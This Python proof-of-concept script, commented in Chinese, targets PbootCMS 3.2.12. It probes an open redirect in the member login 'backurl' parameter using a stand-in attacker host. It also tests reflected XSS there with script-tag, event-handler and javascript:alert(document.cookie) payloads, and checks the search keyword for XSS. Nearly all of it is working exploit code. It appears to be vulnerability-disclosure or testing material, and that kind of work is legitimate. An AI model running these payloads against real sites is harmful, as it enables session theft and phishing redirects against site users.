"""
PbootCMS 3.2.12 - XSS/开放重定向 PoC
VULN-05: XSS/Open Redirect via backurl parameter

用法:
    python poc_xss_redirect.py --url http://localhost/PbootCMS-3.2.12

前提:
    - 目标站点已开启会员登录功能
"""

import argparse
import requests
import sys
from urllib.parse import urljoin, quote


def banner():
    print("=" * 60)
    print(" PbootCMS 3.2.12 XSS/Open Redirect PoC")
    print(" VULN-05 | CVSSv3: 7.4 | HIGH")
    print("=" * 60)


def test_open_redirect(base_url, session):
    """测试开放重定向"""
    print("\n[*] 测试开放重定向...")
    print("-" * 50)

    # backurl 参数在登录页面模板替换中使用
    test_url = urljoin(base_url, "/member/login?backurl=https://evil.example.com")
    print(f"[*] 请求: {test_url}")

    try:
        resp = session.get(test_url, timeout=10)
        if "https://evil.example.com" in resp.text:
            print("[!!!] 开放重定向确认!")
            print("      页面中包含外部URL，登录成功后将跳转到攻击者控制的站点")

            # 提取上下文
            idx = resp.text.find("https://evil.example.com")
            start = max(0, idx - 80)
            end = min(len(resp.text), idx + 100)
            context = resp.text[start:end].replace("\n", " ")
            print(f"      上下文: ...{context}...")
            return True
        else:
            print("[-] 页面中未找到外部URL (可能已过滤)")
    except Exception as e:
        print(f"[!] 请求异常: {e}")

    return False


def test_xss_backurl(base_url, session):
    """测试反射型XSS via backurl"""
    print("\n[*] 测试反射型XSS (backurl参数)...")
    print("-" * 50)

    xss_payloads = [
        {
            "name": "script标签注入",
            "backurl": '"><script>alert(1)</script>',
            "detect": "<script>alert(1)</script>",
        },
        {
            "name": "事件处理器注入",
            "backurl": '" onmouseover="alert(1)" x="',
            "detect": 'onmouseover="alert(1)"',
        },
        {
            "name": "JavaScript协议",
            "backurl": "javascript:alert(document.cookie)",
            "detect": "javascript:alert",
        },
    ]

    for payload in xss_payloads:
        test_url = urljoin(base_url, f"/member/login?backurl={quote(payload['backurl'])}")
        print(f"\n[*] Payload: {payload['name']}")
        print(f"    URL: {test_url[:120]}...")

        try:
            resp = session.get(test_url, timeout=10)
            if payload["detect"] in resp.text:
                print(f"[!!!] XSS确认! 未转义的payload出现在响应中")

                idx = resp.text.find(payload["detect"])
                start = max(0, idx - 60)
                end = min(len(resp.text), idx + len(payload["detect"]) + 60)
                context = resp.text[start:end].replace("\n", " ")
                print(f"      上下文: ...{context}...")
                return True
            else:
                print(f"    [-] payload被过滤或转义")
        except Exception as e:
            print(f"    [!] 异常: {e}")

    return False


def test_keyword_xss(base_url, session):
    """测试搜索关键词XSS"""
    print("\n[*] 测试搜索关键词反射XSS...")
    print("-" * 50)

    # ParserController.php 第65行:
    # $content = str_replace('{pboot:keyword}', get('keyword', 'vars'), $content);
    # 'vars' 类型仅允许: 中文、字母、数字、横线、点、逗号、空格
    # 所以XSS payload会被vars过滤器拦截

    search_url = urljoin(base_url, "/search?keyword=<script>alert(1)</script>")
    print(f"[*] URL: {search_url}")

    try:
        resp = session.get(search_url, timeout=10)
        if "<script>alert(1)</script>" in resp.text:
            print("[!!!] 搜索关键词XSS确认!")
            return True
        else:
            print("[-] 搜索关键词已被vars过滤器保护 (预期行为)")
            print("    vars过滤: 仅允许中文、字母、数字、横线、点、逗号、空格")
    except Exception as e:
        print(f"[!] 异常: {e}")

    return False


def main():
    banner()

    parser = argparse.ArgumentParser(description="PbootCMS XSS/Redirect PoC")
    parser.add_argument("--url", required=True, help="目标URL")
    args = parser.parse_args()

    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    })

    base_url = args.url.rstrip("/")
    print(f"\n[*] 目标: {base_url}")

    r1 = test_open_redirect(base_url, session)
    r2 = test_xss_backurl(base_url, session)
    r3 = test_keyword_xss(base_url, session)

    print("\n" + "=" * 60)
    print(" 测试结果汇总")
    print("=" * 60)
    print(f"  开放重定向:     {'VULNERABLE' if r1 else 'NOT CONFIRMED'}")
    print(f"  XSS (backurl):  {'VULNERABLE' if r2 else 'NOT CONFIRMED'}")
    print(f"  XSS (keyword):  {'VULNERABLE' if r3 else 'FILTERED'}")
    print("=" * 60)

    if r1 or r2:
        print("\n建议: 对 backurl 参数添加域名白名单校验")


if __name__ == "__main__":
    main()
